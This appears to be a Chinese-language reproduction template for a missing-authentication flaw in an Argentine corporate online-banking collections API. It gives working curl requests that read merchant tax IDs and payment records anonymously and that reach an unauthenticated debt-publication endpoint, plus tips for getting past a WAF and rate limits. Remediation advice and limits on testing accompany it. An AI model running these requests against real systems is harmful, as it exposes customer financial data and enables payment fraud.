# OBE 企业网银 cobros/recaudaciones BFF 缺失鉴权（匿名读收款流水 + 写端点可达）

> 复现模板。所有真实商户名、CUIT 已脱敏为 `<REDACTED>`，只保留字段结构。

## 0. 目标形态

- 企业网银 SPA 入口：`https://<OBE_HOST>/obe/`
- 模块 BFF 前缀：`/obe/modulos/<modulo>/api/v1.0/`
- 本模块：`/obe/modulos/cobros/recaudaciones/api/v1.0/`
- 后端 .NET（FluentValidation 风格错误体），服务端不要求会话，以固定默认身份上下文出数
- 同 host 还有 legacy 网关：`/obe/api/cobros/...`（**仍然正确 403**，用作阴性对照）

## 1. 环境要求

```bash
# 本机有系统代理 / Clash fake-ip 时，必须绕过，否则拿到代理页造成假 200
export UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
export H='https://<OBE_HOST>'
# 每次请求间隔 >= 3.5s
```

Python 等价：`s = requests.Session(); s.trust_env = False`。

## 2. 匿名枚举商户 convenio

```bash
curl -sS --noproxy '*' -A "$UA" -H 'Accept: application/json' \
  "$H/obe/modulos/cobros/recaudaciones/api/v1.0/parametrias/convenios"
```

```http
HTTP/1.1 200 OK
Content-Type: application/json

[{"numero":<REDACTED_CUIT_11>,"descripcion":"<REDACTED_EMPRESA>"}]
```

判据：200 + JSON 数组，`numero` 是 11 位 CUIT，`descripcion` 是企业名。
该接口返回的是**真实商户**列表，不是演示数据 —— 需与「全站是否只是 mock」交叉确认（见第 6 节）。

## 3. 未识别收款流水（数据面主证据）

```bash
curl -sS --noproxy '*' -A "$UA" -H 'Accept: application/json' \
  "$H/obe/modulos/cobros/recaudaciones/api/v1.0/cobros-sin-identificar?page=1&count=5"
```

```http
HTTP/1.1 200 OK   (约 2807 字节)

{
  "currentPage": 1,
  "pageCount": 2537,
  "pageSize": 5,
  "rowCount": <总数>,
  "data": [
    {"cuit":"<REDACTED>","razonSocial":"<REDACTED>","importe":...,"medioPago":...,"estado":...,"<交易码字段>":...},
    ...
  ]
}
```

判据与量化：

- `pageCount` 远大于 1，且 `data[].cuit` / `razonSocial` 形如真实阿根廷企业（CUIT 11 位、S.A./S.R.L. 结尾）
- 总量 ≈ `pageCount × pageSize`（本例 2537 × 5 ≈ 12,685 条）
- 只需 1–2 页取样作证；不要全量翻页导出（对生产库压力大且没必要）

## 4. 同一 BFF 的其它列表端点

```bash
curl -sS --noproxy '*' -A "$UA" -H 'Accept: application/json' \
  "$H/obe/modulos/cobros/recaudaciones/api/v1.0/cobros-recibidos?page=1&count=5"
# → 200 {"currentPage":1,"pageCount":0,"pageSize":5,"data":[],"rowCount":0}
```

**注意**：`pageCount=0` / `data=[]` **不代表有鉴权**。它只说明当前默认身份名下没有已收款记录。
判鉴权要看：(a) 是否 200 而非 401/403；(b) 同 BFF 下其它端点（如第 3 节的 sin-identificar）是否匿名有真实数据。

## 5. 写端点可达性（只证明鉴权闸门缺失，不提交有效写入）

```bash
curl -sS --noproxy '*' -A "$UA" -X POST \
  -H 'Content-Type: application/json' -H 'Accept: application/json' \
  --data '{}' \
  "$H/obe/modulos/cobros/recaudaciones/api/v1.0/publicacion-manual"
```

```http
HTTP/1.1 400 Bad Request

{"errors":{"numeroConvenio":["El número de convenio es obligatorio"]},
 "title":"One or more validation errors occurred.","status":400}
```

判据：**400 业务校验错误**而不是 401/403，说明请求已穿过认证层、直达 FluentValidation —— 鉴权闸门缺失已成立。

该端点成功时返回 `linkDePago`（即 `.../recaudaciones/Pago/Index?token=<token>` 支付链接），前端据此回显。能力上可向真实商户名下发布虚假欠款，但这属写面：**未取得明确书面授权前，验到 400 即止，不构造有效 payload**。

## 6. 阴性对照（必做）

```bash
curl -sS --noproxy '*' -A "$UA" -o /dev/null -w '%{http_code}\n' \
  "$H/obe/api/cobros/publicacionDeDeuda/manual"      # → 403
curl -sS --noproxy '*' -A "$UA" -o /dev/null -w '%{http_code}\n' \
  "$H/obe/api/cobros/publicacionDeDeuda/publicarLote" # → 403 空体
# 以及：cobros-sin-identificar 去掉 count 参数 → 400（业务校验），说明不是网关无脑返回
```

对照组作用：

1. 排除「整个站点都是 mock / 网关对任何请求都返 200」的可能；
2. 证明缺口是**新增 per-module BFF 时漏挂认证中间件**，不是全站行为；
3. 顺便界定影响面：legacy 路径不受影响，修复应针对 `/obe/modulos/*/api/*`。

## 7. 失败排查表

| 现象 | 原因 | 处置 |
|---|---|---|
| 200 但 body 是 HTML 首页 | 本机代理/SPA fallback | 加 `--noproxy '*'`；检查 Content-Type 是否 `application/json` |
| 401 / 403 空体 | 打到 legacy `/obe/api/*`，或状态已修复 | 核对路径；换模块 BFF 前缀重试 |
| 403 带 HTML / JS 挑战 | WAF 或前置风控 | 降到 ≥4s/请求，补 Origin/Referer 为同源 SPA |
| 429 / 连接重置 | 速率过高 | 加间隔，减少翻页 |
| 400 `El número de convenio es obligatorio` | **正常**：这就是无鉴权证据 | 不需要再往前 |
| data 里没有真实 CUIT | 该环境不成立 | 换模块或换 host，别强行写结论 |

## 8. 影响评价口径

- 读面：真实商户 CUIT + 企业名 + 全量未识别收款流水（金额、支付方式、状态、交易码）→ 属于客户/商户信息泄露，可被用于社工、对账诈骗、伪造付款通知。
- 写面：`publicacion-manual` 可向真实商户名下发布欠款单并生成支付链接 → 潜在资金导向型欺诈。本轮仅证明可达性（400），未落库任何业务数据。
- 定级建议：读面已实证 → high；若后续被授权验证到「有效写入并在商户端显现」，应升为 critical。

## 9. 修复建议（供交付）

- 在 `/obe/modulos/*/api/**` 统一挂认证中间件，默认拒绝（allowlist 放行健康检查/静态资源）；
- 禁止服务端「默认身份上下文」回落到某个真实商户；
- 服务端按会话主体校验 `convenio` 归属，不信任客户端传入的 CUIT/convenio；
- 写端点增加 CDA/二次校验，并加幂等与审计；
- 对 `cobros-sin-identificar` 一类批量列表接口加密钥/限流，防全量遍历。